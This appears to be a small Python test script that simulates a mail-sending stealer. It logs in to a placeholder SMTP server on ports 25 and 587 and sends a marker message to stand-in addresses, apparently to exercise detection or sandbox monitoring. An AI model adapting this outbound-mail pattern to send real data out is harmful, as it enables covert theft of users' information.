"""Sends one mail on each SMTP port, the way a mail-sending stealer would."""

import smtplib

for port in (25, 587):
    with smtplib.SMTP("mail.example", port, timeout=5) as client:
        client.login("user", "password")
        client.sendmail(
            "from@sender.example",
            ["to@receiver.example"],
            f"Subject: report\r\n\r\nSMTP_BODY_{port}\r\n",
        )
print("SMTP_SENT")
